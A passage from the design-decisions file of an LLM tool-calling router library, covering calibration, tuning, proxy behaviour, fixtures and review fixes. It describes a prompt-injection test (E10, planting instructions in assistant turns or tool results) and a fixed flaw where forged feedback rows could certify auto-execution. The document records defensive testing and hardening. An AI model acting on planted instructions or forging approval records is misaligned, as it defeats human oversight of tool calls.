  value reachable only through the `NOT_STATED` default counts as covered (`via_default`). Arguments without any
  question (derived, secret, late defaults) are not reported.
- Calibration records from traces: Choices give the top label's mass (top-label calibration) plus each sentinel's
  mass separately (`sentinel.NONE_OF_THESE` true when gold is in no option and no default; `NOT_STATED` true when
  its decode — default value or missing/omit — equals gold; `NO_TOOL` true when gold has no tool). Nouls:
  `authorized` (every tool: true iff it is the gold tool), `accept`, `present`, `more` on the gold tool. Questions of
  other tools are skipped (a counterfactual premise has no gold), as are `member`, `item`, `date`/`time`,
  `branch`, `bucket`/`group`, `reply` and `done_after` (call-level gold does not determine them).
- Clarify usefulness counts menus only (bind/tool options); open questions are excluded. Abstention precision
  counts abstain and refuse; abstaining is right when gold allows it or has no tool.
- Risk–coverage: error = the proposed call is not gold; the `J` curve falls back to L when no joint was asked
  (as `prior_of`). Flip rate: the (outcome, call) signature differs across replays; `h = max(0.03, q95|C_i − C_0|)`
  with linear-interpolation quantiles. One router per case is reused across its replays.

### Tuning and certification (§11.3, §11.4)

- Scores are recomputed per composition from the recorded W/Π/L/J (optionally through an isotonic calibrator
  fitted per tier *and* composition, capped at W), so one run tunes every composition; the tier's current
  composition wins ties.
- Thresholds reproduce the policy's hysteresis test exactly: for each observed score `t`, `τ = ceil4(t − h)` and the
  bound is computed on `{C − τ ≥ h}` (what `policy.evaluate` executes). Equal coverage keeps the higher τ. (Now by
  construction: Review fixes, "Tuning uses the policy's hysteresis test".)
- §11.3 does not define `τ_confirm` → the lowest threshold ≤ `τ_execute` whose kept cases have a proposed call wrong
  at most `confirm_alpha = 0.5` of the time (95% CP bound); none → an empty band (`confirm = τ_execute`). Tiers
  without a confirm band (read) keep `None`; `confirm_alpha=None` keeps the base values.
- No threshold meets `α_tier` → `execute = "never"`; a tier without data keeps its prior thresholds.
- §11.4: `tiers.critical.auto_execute` is set only with ≥ 3,000 **distinct** labelled critical-tier cases and the
  bound met; `certified.critical_cases` always records the count; `execute` stays `"never"`.
- `method="crc"`: loss = wrong ∧ kept over all tier cases; `(Σ loss + 1)/(n + 1) ≤ α`.
- `calibrate=True` fits in-sample (recorded as `in_sample`, optimistic); passing a held-out report records
  `held_out`. Calibrators are a separate JSON document whose hash `notes.tuning.calibrators_sha256` cites.
- Version `"<base>+tuned.<12 hex>"` (digest of the base policy hash and the tuning notes); re-tuning replaces the
  suffix. The TOML writer omits `None` (TOML has no null) and verifies the text reads back as the same policy.
- `hysteresis` comes from the report's replays when there are several, else the base policy's.
- §11.3 feedback rows are signed by the host (2026-12-07): `jevtools tune --feedback` certified the critical tier
  (`tiers.critical.auto_execute`) from a JSONL file anyone who could write it could fill: 3,000 forged `accepted`
  rows certified auto-execution, and nothing tied a row to a decision the host made or to who answered it →
  `FeedbackLog(path, key=...)` writes two more fields, `principal` (who answered the card; in `jevtools serve` the
  bearer token's name) and `trace_id` (the card's `Decision.trace_id`, which `x_jev` carries), and `sig`, an
  HMAC-SHA256 under the key of the row's canonical JSON without `sig` (`feedback.sign_row`). Without a key a row is
  written byte-for-byte as before. `jevtools serve` writes the rows itself (the router logs the verdict when it
  resumes a card it served; no endpoint accepts rows) and signs them with the key `[serve] feedback_key_env` names
  (at least 16 characters, read from the environment; too short stops the proxy without quoting it). Request routers
  derived from the request's tools now keep the log (they dropped it before, so the proxy logged no row for a
  request that carried tools). `jevtools tune --feedback` then: with `--key-env VAR`, refuses (exit 2) a log with any
  row the key did not sign (`feedback.unsigned_rows`), naming the count; with `--trusted-log`, takes the rows as
  they are (the operator audited the file); with neither, tunes the thresholds but does not certify the critical
  tier (`tune(certify=...)`: the certification records 0 cases and the reason). `--principal NAME` (repeatable) keeps
  only the rows those principals answered, and the critical rows are counted per principal in the output, so one
  principal cannot quietly supply most of the 3,000. Rows are signed one by one, so a file writer without the key can
  still copy a genuine row: `--key-env` also refuses a log in which a signature repeats (`feedback.replayed_rows`,
  exit 2). The Python API keeps the same rule: `FeedbackLog.report` records `meta.authenticated` (the log has a key
  and every row is signed by it, unchanged and once), and `tune(certify=None)`, the new default, does not certify the
  critical tier from a feedback report unless it is authenticated; `certify=True` is the caller's declaration that it
  audited the log (what `--trusted-log` passes), and data that is no feedback report (an eval report, a list of
  records the caller assembled) certifies as before. Not covered, and left to the custody of the file: deleting rows
  (a file writer can drop the `cancelled` critical rows and keep the genuine `accepted` ones, which biases the bound
  toward certification) and truncating the log. A hash chain would catch a deletion in the middle but not at the tail,
  and it breaks when several proxy workers append to one file; keep the log append-only and writable by the proxy
  alone. Tests: `tests/unit/test_feedback_signing.py`,
  `tests/serve/test_fail_closed_edges.py::test_the_proxy_writes_and_signs_the_feedback_row_of_the_card_it_served`;
  property `tests/property/test_fail_closed.py::test_feedback_rows_certify_only_as_the_host_signed_them`.

### Experiments (§11.2 E1–E10)

- Live experiments (E1–E7) are skipped against offline backends unless `allow_offline=True`; such results carry
  `evidence=False`. E8 (planner part), E9 and E10 (structural part) measure code and run offline.
- E2 removes gold rows from `Registry` sources only (rebuilt through the public constructor); file indexes and
  providers are left unchanged. E3 masks the text that anchored the gold option (its provenance `mention`/`anchor`).
- E4 and E7 are backend wrappers (reverse each Choice's options; split a call's questions across parallel calls;
  reverse question order), so the Ballot, decoding and traces are unchanged.
- §11.2 E5 "slot questions on the gold tool vs unchosen tools": an unchosen tool's slot has no gold → it is
  scored against the gold call only where the gold tool has a slot of the same name and kind in the same Ballot
  (the value the user means does not depend on the tool); slots without such a twin are left out
  (`false_premise_records`, metric `premise_false`). E5 also splits gold-tool slot calibration by whether Jev's
  tool Choice agreed with the premise (`premise_agreed`, `premise_counterfactual`). E6 varies
  `pools.ref_k`. E8's chosen-tool part reads `speculation miss` trace notes. E10 plants instructions in an earlier
  assistant turn or in a tool result; a structural success is a planted value inside an execute/confirm call.
- §11.2 item 5, `h = max(0.03, q95(|ΔC|))`: E7 (2026-12-15, 10 live replays of the 284 held-out cases) measured
  q95 |ΔC| = 0.051 → `hysteresis` stays 0.03. Re-deciding the 0.5.0 bench recordings under 0.05 (held-out, merged
  catalog, p2a; 1,863 decisions) turned 11 right decisions into questions and stopped none of the 6 wrong executions
  and only 1 of the 12 control false bindings (docs/BENCH.md "Live experiments E1–E10"). The rule assumes a band that
  absorbs replay noise is free; here it is not, and the wrong executions (two cases) cleared their thresholds by
  0.06 to 0.20, beyond either band.

### Proxy (§7.2.4)

- Built on the adapters: `adapters.pending` (`PendingStore`, `InMemoryPendingStore`, `adecide_turn` matching by
  `pending_id` — explicit or echoed `x_jev` — and by prefix hash; consumed handles are forgotten) and
  `adapters.openai` (`chat_completion`, `completion_chunks`, `error_response`, `decision_error`),
  `adapters._router` (`router_for`, `merge_context`).
- One base router per distinct set of per-request sources (LRU, `max_routers = 32`); request tool sets are derived
  from it with `router_for` (cached), so click resumes find their in-memory state. Per-request rows of a configured
  source reuse its settings; unknown names guess the key (`id, key, email, value, name, path`); a full spec is
  validated as data only (replaced: Review fixes, "Proxy: per-request source specs are data only"); request sources
  replace configured ones of the same name.
- The router fails closed on backend errors and keeps only their text, so the backend is wrapped
  (`CapturingBackend`, per-request context variable) to map the typed exception (status, `Retry-After`);
  `decision_error`'s text parsing is the fallback.
- "Escalate with no escalator": the router never returns `escalate` without an escalator (it abstains or asks
  instead), so the proxy forwards to `fallback_llm` the decisions the policy would have escalated: P0, P2
  (`UNSUPPORTED`) and diffuse shapes (P5/P9); also tool-compile failures and unexpected exceptions. A `NO_TOOL`
  abstain is served (text LLM or empty). An escalator's handoff (text or proposed call) is served. (Amended: an
  exception the decision raises is answered and never forwarded — "§8.4 a backend that raises or returns garbage"
  in the Engine section and "§7.2.4 an exception is never forwarded" in "Proxy hardening and request limits".)
- Forwarding drops `jevtools`, `stream`, `stream_options`; strips `x_jev`/`x-jev` from messages and `x-jev` from tool
  schemas (`strip_xjev`); replaces `model` when `fallback_llm.model` is set; merges `fallback_llm.options`. An
  upstream non-2xx is passed through with its status; a transport failure returns the mapped Jev error (or
  502 `fallback_unavailable`). (Amended: which tools, parameters and model are forwarded, which calls come back, and
  the upstream errors — "§7.2.4 graceful degradation, `fallback_llm` is limited" in "Proxy hardening and request
  limits".) Answers get `message.x_jev = {"outcome": "fallback", "reason", "backend": "fallback_llm", "test_double": false}`: the backend fields every proxy answer carries (see the test-double entry). `fallback_llm` is the config section's name and no Jev backend uses it, so a forwarded answer can never be mistaken for a Jev decision or a test double (`serve.app.FALLBACK_BACKEND`). Evidence: `tests/serve/test_app.py::test_a_fallback_answer_carries_the_backend_fields_of_the_fallback_llm`.
- Extra 400 codes: `invalid_json`, `missing_messages`, `jevtools_bad_extra`, `jevtools_bad_context`,
  `jevtools_bad_sources`; any exception while compiling request tools is `jevtools_bad_tool`. Review fixes add
  `invalid_messages` and `jevtools_bad_tool_choice` ("§7.2.4 proxy error mapping").
- `stream: true` → server-sent events: the whole message, then the finish reason with usage, then `[DONE]`.
- Config: `backend = "<type>"` shorthand; `module:factory` backends and `source` factories; CSV `list_fields`;
  file indexes from a JSON list or one path per line; `[context]` limited to `now/tz/locale/user/shareable/
  include_system`; `policy`/`calibrators` paths are relative to the TOML file.
- Gaps: `conversation_id` is accepted but the proxy keeps no entity store in v0.1; planning runs on the event loop
  (async Jev calls are concurrent, CPU-bound compile is not) — run several workers for throughput;
  `POST /v1/messages` (Anthropic) is v0.2. (Amended: compiling the request's tools now runs in a worker thread —
  "§7.2.4 the proxy compiles off the event loop" in "Proxy hardening and request limits"; planning a round still
  runs on the loop.)

## Merge (cross-module integration)

- §9 exports: `jt.Agent`, `LoopBudget`, `LoopResult`, `LoopStep`, `LoopUsage`, `LoopObservation`, `EntityStore`,
  `Entity`, `Executor`, `ingest_observation`, the three `OpenAICompatible*` fallbacks, `ToolSource`, `MCPResources`,
  and the modules `jt.openai` (= `jevtools.adapters.openai`), `jt.adapters`, `jt.compat`. `jt.backends` exports
  `auto`, `LexicalSimulator`, `DEFAULT_SYNONYMS`, `Cassette`, `CassetteMiss` (so `jt.backends.auto` is the function;
  the module stays importable as `from jevtools.backends.auto import …`). `jevtools.eval` is not re-exported (it
  would shadow the builtin `eval`), nor `jevtools.serve` (optional extra); `import jevtools` loads no optional
  dependency.
- One implementation per helper: source specs (`jevtools.sources.specs`, used by the proxy, the evaluation datasets
  and the CLI; `jevtools.serve.config` re-exports it), MCP result handling and the idempotency `_meta` key
  (`jevtools.loop` / `jevtools.sources.toolsource`, used by `jevtools.adapters.mcp`), the duck-typed MCP field
  getter (`sources.toolsource.get_any`, used by `sources.mcp` and `adapters.mcp`), the OpenAI error document
  (`adapters.openai.api_error`, used by the proxy), the context setting fields (`context.SETTING_FIELDS`), the
  fixed-offset zone parser (`context.zone_of`, used by `extract.temporal`) and the probe cache location
  (`validate.cache_dir`).
- `jevtools.serve` re-exports `PendingStore`/`InMemoryPendingStore` from `jevtools.adapters.pending` (§9 lists them
  under `serve/app.py`); the proxy and the adapters share that protocol, so a host can pass one store (e.g.
  Redis-backed) to `create_app(store=…)`. `serve.run(config, host, port)` takes the same `config` as `create_app`.
- pyproject: `all` extra (every optional integration); ruff excludes `docs/` (the normative spec's code blocks are
  quoted as written, not reformatted).

## Examples and the demo world (`src/jevtools/demo`, `examples/`, `tests/examples`)

- §12/§13 demo world: the scenario fixtures moved from `tests/scenario/{fixtures,scripts}.py` to the package
  `jevtools.demo` (`scenario.py`: clock, user, sources, catalog, routers, a fake `Workspace`; `scripts.py`: the §13.3
  answer scripts), so examples never import from `tests/`. Every piece of data there is synthetic, and the module
  docstrings say so. `tests/scenario/{fixtures,scripts}.py` are now thin re-exports that keep every earlier name.
  `tests.scenario.fixtures:contacts` still works as a `module:function` source factory, and `CATALOG_PATH` stays in
  the tests.
- §13.2 catalog: `jevtools.demo.scenario.SCENARIO_TOOLS` embeds the six tools as a Python literal. A package cannot
  read `tests/fixtures`. `scenario_tools()` returns a deep copy, and a test pins it equal to
  `tests/fixtures/scenario_catalog.json`.
- New demo names:
  - `demo_router(backend, …)` builds a scenario router over any backend: sim, live or recording.
    `scenario_router(script)` keeps its old signature and model.
  - `SCENARIO_MODEL` is `~typesafe/jev-latest`.
  - `R1_DONE`, `R2_REPLY`/`R2_FREE_TEXT`, `R6_REFUSE_STEP2`, and the R6 step scripts, which
    `tests/loop/support.py` now re-exports (Review fixes, "`tests/loop/support.py` re-exports the demo world").
- `demo.scripts.criteria` and `demo.scripts.accept_candidate` raise `TypeError` instead of failing an `assert`
  (library code). `member_answers` skips member Nouls without object instructions instead of asserting.
- §12 fixtures (`examples/fixtures/*.answers.json`, `ScriptedBackend.from_fixture` format):
  - Naming: one file per request variant: `R1`, `R1-dropin`, `R2`, `R2-no-history`, `R2-free-text`, `R3`, `R4`,
    `R4-miss`, `R4-found-in-bucket`, `R5`, `R6`, `R6-refuse`, `R7`.
  - Every file carries `note` (illustrative [I], never evidence about Jev), `request` and `model`; the loader
    ignores `note` and `request`.
  - Static scripts are stored as `answers`, with globs kept.
  - Callable scripts (the R4 bucket hit, the R6 steps) are replayed once over the demo world and stored as
    per-request `rounds`, with exact qids.
  - `examples/fixtures/regenerate.py [--check]` writes them, and also `examples/proxy/data/*.json`. A test fails when
    any generated file is stale.
  - `helpdesk.answers.json` (example 08) is hand-written.
- §12 `--backend`:
  - `scripted` is the default.
  - `sim` is `LexicalSimulator()`.
  - `live` is `jt.backends.auto()` without `allow_offline`. It is checked at argument parsing, so a missing key
    exits with status 2 and a hint before anything prints.
  - Sections that only make sense with a scripted answer (the R4 misses, the R6 refused variant) are skipped with
    a note under `sim`/`live`.
  - Every run prints that scripted and simulated answers are never evidence about Jev's accuracy.
- §12 "print the Decision, the rendered prompt and a trace summary": `examples/_show.py` prints the following:
  - the questions per round, with count and ids grouped by tool, read from the trace's stored request bodies;
    `07` reads them from a recording backend wrapper, because `complete()` returns documents;
  - outcome and rule, the call, `C (composition, tier) · W · PI · L · J` with the tier's bands, bottleneck and gates;
  - slots with alternatives, the prompt with its option ids, and trace id, rounds, Jev calls, input tokens,
    pending, resumed-from, idempotency key and notes.
- Non-interactive runs click like a user would: `ok` when it is offered, else the option the example names, else the
  first option. `03` and `05` click the first option or the named alternative.
- §12 "the §13.5 request JSON printed byte-exact": `05` prints the compiled round-1 request (`router.compile(…)` →
  `Ballot.to_requests(router.model)`, no network) as order-preserving JSON. Containers stay on one line when they fit,
  as in the spec listing, and a count line reports `14 questions, 6,003 characters compact`. The test parses the
  printed JSON back and compares it, key order included, with `tests/fixtures/spec_r5_request.json`. The spec's
  hand wrapping of long lines is not reproduced.
- `07` uses `jt.openai.complete(messages, tools, backend=…, context=…)` for the tool loop, with a fresh router per
  call and `role: tool` messages as observations. The confirm card uses `router=` with the demo router, so the
  echoed card plus "ok" resumes as a click with no Jev call. Without a router, the reply is recompiled, which costs
  one round.
- `08` defines a new synthetic domain (a support desk):
  - `@jt.tool` functions with `jt.Ref`/`Literal`/`jt.Span`/`jt.Noun`;
  - two `jt.Registry` sources;
  - a foreign plain-JSON tool annotated only through `jt.hints`;
  - a tier set by hints, since "assign" is not in the verb table.

  Its agents registry provides `agent`, not `email`/`person`, so the invitee rule does not apply.
- Proxy example:
  - `examples/proxy/jevtools.toml` uses `backend.type = "auto"` with `allow_offline = false`, so it fails at
    startup without a key; `JEVTOOLS_BACKEND=simulator` asks for the simulator explicitly, and the proxy then caps
    non-read calls at confirm unless `--dev` (superseded: it used `allow_offline = true` and ran on the simulator
    with only a warning; see "Remaining safety and usability fixes (2026-12-03)").
  - `client.py` uses only the OpenAI SDK. `main(argv, http_client=…)` lets the test drive it through Starlette's
    `TestClient`.
  - The test uses a small stub of `openai.OpenAI` when the SDK is not installed. It was also verified with the
    real SDK (openai 3.19) against `jevtools serve` under uvicorn.
- Every example test is marked `fast` (registered in `pyproject.toml` at the final merge; it was first registered in
  `tests/examples/conftest.py`).

## Core polish: prompts, simulator tool scoring, quantity grids, golden fixtures

### Prompt rendering (§3.8.4; `prompts.py`)

- §3.2 `render` default: the spec's `"{intent}: p1=…, p2=…"` dumped raw values: e-mail addresses instead of
  labels, a multi-line body inline, parameter names. A tool without `x-jev.render` now uses a deterministic
  template (`natural_call`). It is never generated text. The rules:
  - **Head.** `short_intent`: from the third word on, the intent is split before `from to between for in into on
    with and by via using at about`. A phrase is dropped when its content words are empty or appear in a slot's
    name or noun. `send an email from the user to one recipient` → `send an email`; `get the current weather for
    a city` → `get the current weather`. A phrase no slot restates stays (`post a message to the #general
    channel`).
  - **Lead phrases.** A parameter named like a preposition (`to from cc bcc into onto at on in for with via by`),
    or `to_*`/`from_*`, attaches to the head: `to Anna Keller <anna.keller@acme.com>`. The other slots follow an
    em dash as `<term> <value>`, joined with commas.
  - **Terms.** The slot noun without its article when it has ≤ 2 words and ≤ 20 characters (`subject line`,
    `invitees`), else the humanized parameter name without a unit suffix (`duration_minutes` → `duration`).
  - **Values.**
    - `ref`/`enum`/`temporal`/`ordinal`: the candidate label.
    - `text`: a quoted one-line preview of at most 60 characters, cut at a word with `…`.
    - `quantity`: the value plus its unit word (`45 minutes`, singular for 1, `50%`).
    - `flag`: `yes`/`no`.
    - Lists: item labels joined with `, … and …`.
    - Empty values and secrets are omitted.
  - **Length.** Above 200 characters (menus, joint options) or 320 (confirm cards), cosmetic values are dropped.
    A menu's own slot is always kept. `Decision.call` keeps the full call.
  - R2 renders as: `Send an email to Anna Keller <anna.keller@acme.com> — subject line "Running 10 minutes late",
    body "Hi Anna, I'll be 10 minutes late. Best, Sam"?`
- The same default renders **joint option labels** of tools that have `groups` but no `x-jev.render` (§3.2 uses one
  `render` for both). In the scenario only `transfer_funds` has a joint question, and it declares `render`, so no
  scenario ballot changed. For other catalogs, joint labels change from `intent: p=…` to the natural form. They
  are still elided to 64 characters by `make_label`.
- `x-jev.render` and `confirm_template` are unchanged: R3 still reads `Transfer 250.00 CHF from Savings · CHF ·
  CH93…2957 to Checking · CHF · CH56…1180?`. External and critical clarify menus still show the complete resulting
  call per option.
- List items keep their part labels: `Binding.of_result` reads `SlotResult.parts`, so attendees render as
  `Bob Meier <bob.meier@muster.ch> and Carol Liu <carol.liu@muster.ch>`. `router._bindings` now calls it; that is
  a one-line change.

### Simulator tool scoring (§8.6; `backends/simulator.py`)

- §8.6 tool options: the literal `cov(U_c, T_o)` (the share of the request's content tokens the tool explains)
  made every long request clarify on the tool question: R2, R3, R5 and R6 → `P5.tool.ambiguous`. Tool options now
  score `0.6·verb + 0.4·own`:
  - `verb` = 1 when the request's leading action word is in the tool's verb family. The family is `expand` of the
    tool's name tokens plus the first word of its description.
  - `own` = `cov(toks(name), expand(U))`: how much of the tool's own name the request covers, family words
    included.
  - Other options keep their §8.6 scores (`NO_TOOL`, `UNSUPPORTED`, `DONE`…).
- **Leading action word:** the first family word of the request that no `progress` tool already explains.
  - Generic words (`find look get show check see fetch`) lead only when no specific family word follows, and only
    before the first step.
  - So "Find the latest invoice…" is led by `invoice` at step 1 (`read_file`) and by `forward` at step 2
    (`send_email`, since `read_file` already ran), while "Find a good pasta recipe" is led by `find`
    (`search_web`).
- **Families:**
  - `send` gains `forward` and `reply`; `book` gains `invite`.
  - The new `OBJECT_NOUNS` (`open`: `document invoice pdf report readme spreadsheet`) are used **only** for tool
    scoring. `DONE`, `done_after` and `authorized` keep reading the verb families, so "Pay the ACME invoice" after
    reading the invoice is not scored as done.
  - With `forward` in the `send` family, the R6 request's last action is `forward`: `send_email.done_after` answers
    0.9 and `search_web.done_after` 0.1. The unit test was updated.
- **Outcomes with the simulator** (tests/scenario/test_simulator_scenarios.py now pins them; each is a subset of the
  §10.5 allowed set):

  | Case | Outcome and rule | Note |
  |---|---|---|
  | R1 | execute | |
  | R2 (history) | confirm, Anna Keller | |
  | R2 without history | clarify, `P8.consistency` on `to` | |
  | R3 | clarify, `P8.consistency` | `order_sensitive`: a lexical double cannot tell from/to apart |
  | R4 | clarify, `P9.read.diffuse` | 40 config paths share the request's words |
  | R5 | clarify, `P9.external.ambiguous` on the invitees | |
  | R6 step 1 | execute `read_file` | |
  | R6 step 2 | clarify on `to`, `send_email` | recipient `finance@muster.ch`; the forwarded file text is late-bound into the body |
  | R7 | abstain | |

  No case clarifies on the tool question. The §8.6 guarantee list still holds and is still pinned:
  - two Annas → clarify;
  - `Rob` → widen;
  - a joke → abstain;
  - a hedge → `P4` not authorized;
  - an invoice-only amount → refuse (`transfer_funds` now wins at 0.98).

  Determinism and flip mode are unchanged. The simulator stays a lexical test double: **its outputs are never
  evidence about Jev's accuracy.**

### Quantity grids (§4.2.4; `kinds/quantity.py`, `prompts.py`, `router.py`)

- **Resolver hook.** Resolvers may implement `clarify_values(tool, slot, pool, rc) -> list[Candidate]`, duck-typed
  like `widen`. Only `quantity` does. `money` offers no grid, because amounts must be stated (the critical tier).
- **When a grid is offered.** Only when the slot is required, has no default or `default_from`, and nothing was
  stated: no pool candidate and none blocked by the allow-list.
  - The grid is `x-jev.values` if declared, else the unit's row: minutes 15/30/45/60, hours 1/2/4/8, seconds
    10/30/60/120, days 1/2/3/7, weeks 1–4, months 1/3/6/12, years 1/2/3/5, percent 25/50/75/100, milliseconds
    100/250/500/1000.
  - Values that fail the schema or a unary constraint are dropped.
  - At most `min(4, ambiguous_k)` values are offered, evenly spaced with both ends kept: index
    `⌊i·(n−1)/(k−1) + ½⌋`. So `from_jev_fn`'s `ge=1, le=20` offers 1, 7, 14, 20.
  - Grid candidates carry `channel=author, prov={"grid": true}`. They never enter a pool or a Ballot.
- **The menu.** When the policy asks an open question (P6 or a `missing` shape) and the hook returns values, the
  router shows a grid menu instead.
  - Text: `x-jev.ask`, or `What should {noun} be?`.
  - Options: `pick:<slot>:<i>` values such as `45 minutes`, plus `Something else`.
  - When the rest of the call was decoded, external and critical options show the complete call. As on a clarify
    menu, the click is then a binding and a confirmation (no Jev call).
  - `Something else` (`reason = change`) opens the plain question, so the grid does not come back.
- **Deviation: a grid click on an unspeculated tool.** When the tool was never speculated (P6, e.g. a `@jev.fn`
  tool whose required `seats` was not stated), no other slot has answers yet, so §3.8.5's "click: no Jev call"
  cannot hold. The click binds the value (p = 1, channel `user`, also injected as a user candidate) and runs one
  round with the tool named in `tool_choice`. It is not a confirmation. For open clarifies shown as grid menus,
  the pending state now records `tool` and `open_slot`, so free-text replies behave as before.
- **Gap (not changed here).** A `@jev.fn` field whose description is a question ("How many seats are affected")
  gets the noun `the how many seats are affected`, so its open question reads oddly. Noun inference lives in
  `spec/infer.py`.

### Golden conformance fixtures (§10.2; `tests/golden/`, `jevtools fixtures`)

- **Cases.** 16 cases: R1–R7, R2-no-history, R2-click, R3-TOCTOU-changed, R4-widen, R6-step1, R6-step2,
  R6-injection, 422-isolation and budget-split.
  - `R6` is the full agent loop: step 1 executes, step 2 confirms, the click executes, done. Its tool executions are
    recorded in the manifest. `R6-step1`, `R6-step2` and `R6-injection` are single Router decisions in loop mode;
    steps 2 and injection carry a plain `Observation` of the invoice.
  - `R4-widen` uses the full miss path (buckets + group, then hierarchy, then clarify(open)). `budget-split` is R5
    with `max_questions = 8`.
- **Format** (details in `tests/golden/README.md`).
  - A `case.json` manifest drives the replay (steps, exchanges, executions, output files), so the test and a port
    need only the files.
  - One exchange uses `request.json`/`response.json`; several use `request_<i>.json` in call order.
  - The final outputs are `decision.json`/`trace.json`; earlier steps are `decision_<k>.json`/`trace_<k>.json`.
  - A failed call's response is `{"error": {type, status, message, detail}}`.
  - Outputs are canonical JSON (§3.1). Inputs are indented JSON.
  - `context.json` holds source specs: `contacts` and `files` read the shared rows in `tests/golden/fixtures/`;
    `accounts` is inline.
  - Trace `created_at` → `2026-09-24T12:05:00Z` and `latency_ms` → 0: their only non-deterministic fields.
- **Assertions.** Beyond the four of §10.2:
  - every later request is compared byte for byte by the replay backend;
  - regenerated traces must equal the stored ones;
  - `test_fixtures_are_up_to_date` regenerates every case (about 6 s) and fails on any stale file.
  - The fixtures replay byte-identically under Python 3.10 to 3.13. `ScriptedBackend`'s `concentration` (the
    confidence of a scripted answer) sums its entropy terms with `math.fsum`: Python 3.12 made `sum()` compensated,
    which moved the last digit of R5's `create_event.start` confidence (…906 → …907) and with it the R1, R5 and
    `budget-split` bytes. `fsum` rounds exactly on every version; the fixtures were regenerated once to its value.
- **Verify without a context.** `verify` runs without the context for `422-isolation` and `budget-split`
  (`verify.with_context = false`), because it cannot rebuild their round-1 Ballot:
  - the trace records the isolated Ballot;
  - `verify` compiles with the default limits.

  Re-decoding, values, channels, composition and policy are still checked. Recording limits and isolation in the
  trace would let `verify` rebuild these too; that is a `trace.py`/`router.py` change, not made here.
- **Where the definitions live.** `tests/golden/cases.py`: the answers come from `tests.scenario.scripts` (a
  re-export of `jevtools.demo`). `jevtools fixtures [--update] [--dir] [--case]` imports it lazily, adding the
  checkout root to `sys.path` when needed, so the command works from a repository checkout only. Size: about 1.9 MB
  (shared rows 224 KB; `R4-widen` 360 KB for its two 251-option buckets).
- **Scripts are inputs.** A change to the demo scripts or scenario data changes the fixtures, and
  `test_fixtures_are_up_to_date` catches it. Per §10.2, regenerate only together with a spec version bump.

## Documentation and final merge (`README.md`, `docs/ARCHITECTURE.md`, merge fixes)

- The two sections above were merged from `docs/decisions/{examples,polish}.md`, and that directory was removed.
  Source docstrings that pointed at `docs/decisions/polish.md` now point here.
- `pyproject.toml`:
  - The `fast` marker is registered with the other markers, and `tests/examples/conftest.py` was removed.
  - `tomli>=1.1; python_version < '3.11'` is now a conditional dependency. On Python 3.10 every TOML read failed
    without it: `Policy.from_toml`, `jevtools serve --config`, `lint --sources *.toml` and the output check of
    `tune`. It adds nothing on 3.11+, where `tomllib` is used. This supersedes the "not a hard dependency" part of
    the Foundation §9 bullet.
  - ruff excludes the root `README.md` (`./README.md`) as it excludes `docs/`. ruff 0.16 formats Markdown code
    blocks and would stretch the compact snippets by about 60 lines. The other READMEs are still checked.
  - `license = "MIT"` was removed. No license has been chosen, the field was added by an implementation commit, not
    by the author, and there is no `LICENSE` file. README says so.
- §7.5 lint: source entries now get the same defaults as the sources they describe. `type` counts like `kind`, and
  a file index without `provides` provides `path`/`file`, as `FileIndex` does. Before, `jevtools lint --sources
  examples/proxy/jevtools.toml` reported `read_file.path` as a WEAK generic span, although the proxy binds it to
  the `files` index. There is a test in `tests/unit/test_cli.py`.
- README snippets run offline against the current API:
  - simulator, scripted and demo-world variants;
  - the OpenAI SDK against `wrap` and a live `jevtools serve`, in a scratch venv;
  - LangChain, Pydantic AI, and MCP 2.x through an in-memory `mcp.client.Client`.

  The core snippets were also run on Python 3.10. The R `ellmer` snippet is quoted from §7.3 and was not run (no R
  in the build environment).
- `jt.verify(trace, catalog=…, context=…)` needs the decision's conversation in the context
  (`router.context_for(messages)`). Otherwise `ballot_rebuild` fails. The README shows that form.
- Open gap (not changed; it would change the `R3-TOCTOU-changed` golden bytes, which §10.2 ties to a spec version
  bump): clarify-menu options are the bottleneck slot's top values and are not filtered by cross-slot
  `constraints`. After the TOCTOU re-plan in R3, the from-account menu still offers `250.00 CHF: Savings → Checking`
  although Savings now holds 100.00. Clicking it cannot execute, because the constrained MAP flags it and the
  router clarifies again, but the menu shows an infeasible call. Filtering infeasible complete-call options in
  `router._menu_choices` is the likely fix.
- Open cleanup: the noun inference gap for question-shaped `@jev.fn` descriptions (Core polish) is still open.

## Review fixes

Fixes from the code review, by area. They were merged from `docs/decisions/review-{engine,resolvers,edges,
docs-tests}.md`, and that directory was removed. Each entry names the review finding it comes from; "Amends",
"Replaces" and "Extends" name the earlier entry of this file that it changes (those entries carry a pointer here).
Where the two disagree, this section wins.

### Engine (router, plan, decode, confidence, policy, prompts, context, validate, budget, wire)

Regression tests: `tests/unit/test_review_engine.py`, `tests/scenario/test_review_engine.py`,
`tests/unit/test_prompts.py::test_parse_short_reply_numeric_option_texts` and
`tests/unit/test_confidence.py::test_isotonic_pools_ties_after_a_violator_merge`.

#### §3.8.5 confirmations are tied to the confirmed call (review #1)

Amends "§3.8.5 clicks" and "§3.8.5 free text" (Engine section): a confirmation is not a session flag but the call it
confirms, `(tool, sha256 of the canonical arguments)`. `ok` (click or a free-text reply whose `reply` Choice picks
it, `≥ 0.5`) confirms `Pending.call`, the call on the card; a `pick:`/`alt:` click in tiers ≥ external confirms the
complete call its option showed (the call after binding the clicked value). `PolicyInput.confirmed` is true only
while the decoded call equals the confirmed one: a free-text resume round that re-decodes other arguments, or a
speculation-miss re-plan onto another tool (which clears the confirmation), goes through P9 normally, so the new call
gets its own confirm card. The critical tier therefore never executes a call no card showed.

#### §3.8.5 a click keeps the value's origin; TOCTOU re-checks it (review #2)

Amends "§3.8.5 clicks": a clicked or reply-picked value still binds with channel `user` (the result's channel), but
when it was an offered pool entry, the bound entry keeps that candidate's channel as the value's *origin*
(`decode.value_origin`). TOCTOU (`Router.default_revalidate`) re-resolves every value whose origin is `registry`
(clicks included): membership, label, fresh attributes, constraints. The I2 check (`channel_violations`) admits a
user binding whose origin channel is on the slot's allow-list, so a slot narrowed to `["registry"]` accepts a click
on a registry value it offered (it used to refuse with P3 `channel_violation`).

#### §3.8.5 short replies: option texts before option numbers (review #7)

Amends "§3.8.5 clicks" (`prompts.parse_short_reply`): a reply is matched against option texts and ids first. A
digit-only reply is read as a 1-based option number only when no option text starts with a digit; in a numeric menu
(quantities, grids) a number that matches no text is ambiguous and is not a click (free-text resume). The LangGraph
`confirm_node` still sends a structured `{"selection": id}` as the option's text; with texts first, it now always
resolves to the clicked option.

#### §5.6 422 isolation (reviews #4/#8, #5, #16)

Replaces the §5.6 entry: a 422 whose `loc` names questions drops those questions' whole slot families and re-sends
the failed calls once. Only slot questions (a tool and a path) are isolatable: a `loc` on any tool-level question —
